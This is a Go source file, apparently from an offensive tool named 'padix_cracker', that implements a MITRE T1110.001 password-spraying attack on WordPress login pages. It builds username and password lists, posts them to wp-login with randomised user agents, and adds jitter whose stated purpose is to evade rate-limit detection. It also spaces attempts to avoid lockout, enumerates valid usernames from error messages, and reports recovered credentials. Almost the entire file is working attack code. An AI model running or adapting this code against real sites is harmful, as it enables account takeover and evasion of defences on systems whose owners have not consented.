package t1110001

import (
	"context"
	"fmt"
	"net"
	"net/http"
	"padix_cracker/internal/lib/credgen"
	"padix_cracker/internal/lib/httpx"
	restyhelper "padix_cracker/internal/lib/resty_helper"
	useragent "padix_cracker/internal/lib/user_agent"
	"padix_cracker/internal/terminal"
	"padix_cracker/pkg/constants"
	"padix_cracker/pkg/models"
	"strings"
	"time"

	"github.com/go-resty/resty/v2"
)

type LoginAnalysis struct {
	Success      bool // credentials valid?
	Username     string
	Password     string
	StatusCode   int
	ValidUser    bool   // WP often leaks "invalid username" vs "incorrect password"
	RedirectURL  string // wp-admin redirect = success
	ErrorSnippet string // e.g. "incorrect password", "unknown username"
	Duration     time.Duration
	Err          error
}

type WordpressServiceAttack struct{}

func (WordpressServiceAttack) Name() models.DiscoveryName {
	return models.WordpressDiscovery
}

func (WordpressServiceAttack) Attack(ctx context.Context, discovery models.DiscoveryItem, host string, ip net.IP) ([]models.AttackItem, error) {
	var result []models.AttackItem = []models.AttackItem{}
	// =>check exist login page
	loginUrl, ok := discovery.Evidences[constants.LoginUrlEvidence].(string)
	if !ok || loginUrl == "" {
		return result, fmt.Errorf("not found any login urls")
	}
	// =>generate user,pass
	users, pass, err := generateUserPasswords(discovery, host)
	if err != nil {
		return result, err
	}
	// =>brute force on login page
	terminal.ColoredInfo(fmt.Sprintf("WordPress credential attack (T1110.001) against %s", loginUrl))

	client := restyhelper.NewSprayClient()
	findings, err := SprayCredentials(
		ctx, client, loginUrl,
		users, pass,
		2*time.Second, // per-user delay
	)
	if err != nil && len(findings) == 0 {
		// Only fail hard if we got *nothing* back
		return result, fmt.Errorf("spray credentials: %w", err)
	}
	// Convert LoginAnalysis -> AttackItem
	now := time.Now().Unix()
	for _, f := range findings {
		if !f.Success {
			continue
		}
		result = append(result, models.AttackItem{
			Tactic:     "Credential Access",
			Confidence: 95,
			Severity:   models.CriticalAttackSeverity,
			Target:     loginUrl,
			Timestamp:  now,
			Evidence: []string{
				fmt.Sprintf("valid_credentials:%s:%s", f.Username, f.Password),
				fmt.Sprintf("http_status:%d", f.StatusCode),
				"redirect_to:" + f.RedirectURL,
			},
			Description: fmt.Sprintf(
				"WordPress user credentials recovered for user '%q' and password '%s' T1110.",
				f.Username, f.Password,
			),
		})
	}
	return result, nil
}

/***************************************/
func generateUserPasswords(discovery models.DiscoveryItem, host string) (users []string, passwords []string, err error) {
	var passwordsList []string
	// =>get predefined wp users
	var predefinedUsers []string
	if raw, ok := discovery.Evidences[constants.FoundedUsersEvidence].(string); ok && raw != "" {
		for _, u := range strings.Split(raw, ",") {
			u = strings.TrimSpace(u)
			if u != "" {
				predefinedUsers = append(predefinedUsers, u)
			}
		}
	}
	// =>get domains
	domain, err := httpx.ExtractDomain(host)
	if err != nil {
		domain = ""
	}
	// =>generate usernames list
	usersList, err := credgen.GenerateUsersList(credgen.UsersGeneratorOptions{
		Typ:             credgen.UsernameOrEmailGenerate,
		PredefinedUsers: predefinedUsers,
		Domain:          domain,
	})
	if err != nil {
		return usersList, passwordsList, fmt.Errorf("wp T1110.001 attack credgen users: ", err)
	}
	// fmt.Println("users:", usersList)
	// =>generate passwords list
	passwordsList, err = credgen.GeneratePasswordsList(credgen.PasswordsGeneratorOptions{
		IncludeCommon:   true,
		IncludeUsername: true,
		Usernames:       usersList,
	})
	if err != nil {
		return usersList, passwordsList, fmt.Errorf("wp T1110.001 attack credgen passwords: ", err)
	}
	// fmt.Println("passwords:", passwordsList)
	return usersList, passwordsList, nil
}

// SprayCredentials implements MITRE T1110.001 (Password Spraying)
// One password is tried across all users before moving to the next password.
func SprayCredentials(
	ctx context.Context,
	client *resty.Client,
	loginUrl string,
	users []string,
	pass []string,
	delay time.Duration, // e.g. 30 * time.Second between *passwords*, 1-3s between users
) ([]*LoginAnalysis, error) {

	var findings []*LoginAnalysis
	seen := make(map[string]bool) // track "user:pass" already tried

	for _, p := range pass {
		select {
		case <-ctx.Done():
			return findings, ctx.Err()
		default:
		}

		terminal.ColoredInfo(fmt.Sprintf("[*] Guessing password #%q across %d users", p, len(users)))

		for _, u := range users {
			key := u + ":" + p
			if seen[key] {
				continue
			}
			seen[key] = true

			analysis, err := testWpLoginPage(ctx, client, loginUrl, u, p)
			if err != nil {
				// log but keep spraying — one failure shouldn't abort the run
				terminal.ColoredWarn(fmt.Sprintf("  [!] %s:%s -> %v", u, p, err))
				continue
			}

			if analysis.Success {
				terminal.ColoredSuccess(fmt.Sprintf("  [+] VALID: %s : %s", u, p))
				findings = append(findings, analysis)
				
			} else if analysis.ValidUser {
				terminal.ColoredInfo(fmt.Sprintf("  [~] Valid user, bad pass: %s", u))
				findings = append(findings, analysis) // may be useful recon
			}

			// jitter to defeat naive rate-limit detectors
			if err := sleepWithContext(ctx, jitter(delay)); err != nil {
				return findings, err
			}
		}

		// longer cool-down before next password — the core anti-lockout measure
		if err := sleepWithContext(ctx, delay*3); err != nil {
			return findings, err
		}
	}

	return findings, nil
}
func testWpLoginPage(
	ctx context.Context,
	client *resty.Client, // swap *http.Client -> *resty.Client
	loginUrl, username, password string,
) (*LoginAnalysis, error) {

	start := time.Now()

	// WP login form requires testcookie=1 + a session cookie first
	if _, err := client.R().SetContext(ctx).Get(loginUrl); err != nil {
		return nil, fmt.Errorf("prime session: %w", err)
	}
	client.SetRedirectPolicy(resty.NoRedirectPolicy())
	client.GetClient().CheckRedirect = func(req *http.Request, via []*http.Request) error {
		return http.ErrUseLastResponse // Tell net/http not to follow redirects
	}
	resp, err := client.R().
		SetContext(ctx).
		SetHeader("User-Agent", useragent.RandomUserAgent()).
		SetFormData(map[string]string{
			"log":         username,
			"pwd":         password,
			"wp-submit":   "Log In",
			"redirect_to": loginUrl + "/../wp-admin/",
			"testcookie":  "1",
		}).
		Post(loginUrl)

	if err != nil {
		return nil, err
	}

	body := string(resp.Body())
	// fmt.Println("vvv", resp.Header().Get("Location"), resp.StatusCode())
	analysis := &LoginAnalysis{
		Username:    username,
		Password:    password,
		StatusCode:  resp.StatusCode(),
		Duration:    time.Since(start),
		RedirectURL: resp.Header().Get("Location"),
	}

	// --- Success heuristics (WP-specific) ---
	if strings.Contains(analysis.RedirectURL, "/wp-admin") ||
		strings.Contains(body, "wordpress_logged_in") {
		analysis.Success = true
		return analysis, nil
	}

	// --- Valid-user detection ---
	// WP core returns "Unknown username. Check again..." vs
	// "The password you entered for the username X is incorrect."
	if strings.Contains(body, "incorrect") ||
		strings.Contains(body, "not registered") {
		analysis.ValidUser = strings.Contains(body, "incorrect")
		// analysis.ErrorSnippet = extractWpError(body)
	}

	return analysis, nil
}
